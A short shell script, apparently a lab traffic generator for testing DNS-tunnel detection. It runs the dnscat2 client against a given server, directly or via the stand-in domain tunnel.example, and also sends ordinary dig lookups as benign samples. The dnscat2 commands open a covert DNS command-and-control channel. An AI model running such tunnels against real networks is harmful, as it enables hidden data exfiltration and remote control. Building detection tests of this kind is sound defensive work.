#!/bin/sh
# tag    = dnscat2 client with no domain: every query is "dnscat.<hex>" sent straight to the server (doc/protocol.md: tag prefix)
# domain = dnscat2 client with domain tunnel.example: "<hex>.<hex>.tunnel.example" (doc/protocol.md: domain postfix)
# benign = ordinary lookups: A, MX, PTR (in-addr and ip6.arpa), AD SRV and _msdcs GUID names, CDN names, one long hex label
host="$1"; mode="${2:-tag}"
sleep 4
ip=$(getent hosts "$host" | cut -d' ' -f1)
case "$mode" in
  tag)    timeout 20 dnscat --dns server=$ip,port=53 --secret=labsecret0; true ;;
  domain) timeout 20 dnscat --dns domain=tunnel.example,server=$ip,port=53 --secret=labsecret0; true ;;
  benign)
    q() { dig +tries=1 +time=1 @$ip "$@" > /dev/null || true; }
    for i in 1 2 3; do
      q www.example.com A; q example.com MX; q 4.3.2.1.in-addr.arpa PTR
      q b.a.9.8.7.6.5.4.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.8.b.d.0.1.0.0.2.ip6.arpa PTR
      q _ldap._tcp.dc._msdcs.corp.example SRV; q 2e4a6b9c-1f3d-4e5a-9b7c-0d1e2f3a4b5c._msdcs.corp.example CNAME
      q e1234.dscb.akamaiedge.net A; q d1a2b3c4d5e6f7.cloudfront.net A
    done
    q 0123456789abcdef0123456789abcdef.example.org TXT
    ;;
  *) echo "Error: unknown mode $mode" >&2; exit 2;;
esac
